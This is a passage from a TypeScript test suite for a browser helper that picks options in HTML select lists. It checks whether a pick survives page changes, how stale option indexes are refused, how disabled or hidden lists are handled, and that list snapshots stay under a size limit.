      ["in a later turn", (page) => { setTimeout(() => { page.list.value = ""; }, 5); }, false],
      ["with another list", (page) => { setTimeout(() => { anew(page); }, 5); }, false],
      ["with another list that has it", (page) => { setTimeout(() => { anew(page); (page.document.querySelector("#list") as unknown as { value: string }).value = "kr"; }, 5); }, true],
      ["the list is gone", (page) => { page.document.querySelector("#list")!.remove(); }, true],
    ] as [string, (page: Page) => void, boolean][]) {
      const page = pageOf(COUNTRIES);
      page.list.addEventListener("change", () => { does(page); });
      expect([what, page.picks({ value: "kr" }).error, await page.kept()]).toEqual([what, undefined, kept]);
      // it is asked of each choice once
      expect(await page.kept()).toBe(true);
    }
  });

  it("are said not to be kept where others stand beside it, or its twin, and where another list has it no more", async () => {
    const several = pageOf(`<select id="list" multiple><option value="a" selected>A</option><option value="b" selected>B</option></select>`);
    several.list.addEventListener("change", () => { for (const one of Array.from(several.list.options)) one.selected = true; });
    expect([several.picks({ value: "a" }).error, await several.kept()]).toEqual([undefined, false]);
    const twins = pageOf(`<select id="list"><option value="0">None</option><option value="1">Same</option><option value="1">Same</option></select>`);
    twins.reads();
    twins.list.addEventListener("change", () => { twins.list.options[1]!.selected = true; });
    expect([twins.picks({ index: 2 }).error, await twins.kept()]).toEqual([undefined, false]);
    for (const named of [`id="list"`, `name="slot"`]) {
      const slots = pageOf(`<select ${named}><option value="9">9:00</option><option value="10">10:00</option></select>`), list = slots.document.querySelector("select")!;
      if (named.startsWith("name")) slots.document.elementFromPoint = (() => list) as never;
      list.addEventListener("change", () => { list.outerHTML = `<select ${named}><option value="9">9:00</option></select>`; });
      expect([named, slots.picks({ value: "10" }, ["select"]).error, await slots.kept()]).toEqual([named, undefined, false]);
    }
  });

  it("are said not to be kept in a list without an ID and a name that has come in its place, and nothing is said of another one", async () => {
    const list = (label: string, name = ""): string => `<select aria-label="${label}"${name}><option value="0">None</option><option value="1">One</option></select>`;
    for (const [before, after, kept] of [
      [list("City"), list("City"), false], [list("City"), list("Street"), true], [list("City"), "<p>Thank you</p>", true],
      // of several with one name it is the one that stands there
      [list("City", ` name="row"`), list("City", ` name="row"`), false],
    ] as const) {
      const page = pageOf(`<p>${list("Other", ` name="row"`)}</p><div>${before}</div>`), its = page.document.querySelector("div select")!;
      page.document.elementFromPoint = (() => its) as never;
      its.addEventListener("change", () => { page.document.querySelector("div")!.innerHTML = after; });
      expect([before, after, page.picks({ value: "1" }, ["div select"]).error, await page.kept()]).toEqual([before, after, undefined, kept]);
    }
  });

  it("are asked about for the last choice alone, also where that changed nothing", async () => {
    const page = pageOf(COUNTRIES);
    // a dialog came in between, and nobody asked
    page.picks({ value: "kr" });
    page.list.value = "";
    expect([page.picks({ value: "" }).error, await page.kept()]).toEqual([undefined, true]);
  });

  it("are chosen by their place in a read only where the same one stands there still", () => {
    const REF: [string, string, string] = ["@e1", "snap-1", "doc-1"], first = (page: ReturnType<typeof pageOf>) => { page.document.querySelector("#list")!.insertAdjacentHTML("afterbegin", `<option value="new">New</option>`); };
    for (const between of [false, true]) {
      const page = pageOf(COUNTRIES);
      page.reads();
      if (!between) first(page);
      expect(page.picks({ index: 1 }, REF, between ? () => { first(page); } : undefined).error).toBe("changed");
      expect([page.list.value, page.told]).toEqual(["", []]);
      // by its value it is known wherever it stands
      expect([page.picks({ value: "kr" }, REF).error, page.list.value]).toEqual([undefined, "kr"]);
    }
    // by a selector too, once that list was read
    const read = pageOf(COUNTRIES);
    read.reads();
    first(read);
    expect([read.picks({ index: 1 }).error, read.list.value]).toEqual(["changed", ""]);
    read.reads();
    expect([read.picks({ index: 2 }).error, read.list.value]).toEqual([undefined, "kr"]);
    // not in a list that was not read, nor in one that has come in the place of the one that was
    expect(pageOf(COUNTRIES).picks({ index: 1 }).error).toBe("changed");
    const anew = pageOf(COUNTRIES);
    anew.reads();
    anew.document.querySelector("#list")!.outerHTML = COUNTRIES;
    first(anew);
    expect([anew.picks({ index: 1 }).error, anew.told]).toEqual(["changed", []]);
    anew.reads();
    expect([anew.picks({ index: 2 }).error, (anew.document.querySelector("#list") as unknown as { value: string }).value]).toEqual([undefined, "kr"]);
    // also one that the read has only counted, and one that has come since
    for (const [what, at, index, error] of [["untouched", undefined, 70, undefined], ["another one is there", "afterbegin", 70, "changed"], ["it is new", "beforeend", 80, "changed"], ["there is none", undefined, 80, "no_option"]] as const) {
      const long = pageOf(`<select id="list">${Array.from({ length: 80 }, (_, n) => `<option value="${n}">Option ${n}</option>`).join("")}</select>`);
      expect(long.reads()[0]!.more_options).toBe(30);
      if (at) long.document.querySelector("#list")!.insertAdjacentHTML(at, `<option value="new">New</option>`);
      expect([what, long.picks({ index }, REF).error, long.list.value]).toEqual([what, error, error ? "0" : "70"]);
    }
    // drawn anew with the same ones
    const page = pageOf(COUNTRIES), list = page.document.querySelector("#list")!;
    page.reads();
    list.innerHTML = `${list.innerHTML}`;
    expect([page.picks({ index: 1 }, REF).error, page.list.value]).toEqual([undefined, "kr"]);
  });

  it("are chosen in nothing that nobody can use any more once it has the keyboard", () => {
    for (const [what, error] of [["disabled", "disabled"], ["hidden", "hidden"]] as const) {
      const page = pageOf(COUNTRIES);
      expect([page.picks({ value: "kr" }, ["#list"], () => { page.document.querySelector("#list")!.setAttribute(what, ""); }).error, page.list.value]).toEqual([error, ""]);
    }
    expect(pageOf(COUNTRIES).runs(selectScript({ value: "kr" }))).toEqual({ error: "not_found" });
  });

  it("keep to one size however many lists there are, each with the one that is chosen", () => {
    const lists = pageOf(`<select><option value="${"v".repeat(900)}">${"l".repeat(900)}</option><option value="b">B</option></select>`.repeat(200)).reads();
    const all = lists.flatMap(({ options }) => options as { index: number; label: string; value?: string; selected?: true }[]);
    expect(lists).toHaveLength(200);
    for (const { options, more_options = 0 } of lists) expect([options!.length + more_options, options![0]]).toMatchObject([2, { index: 0, selected: true }]);
    expect(all.reduce((sum, { label, value = "" }) => sum + 40 + label.length + value.length, 0)).toBeLessThanOrEqual(20_000);
  });
});
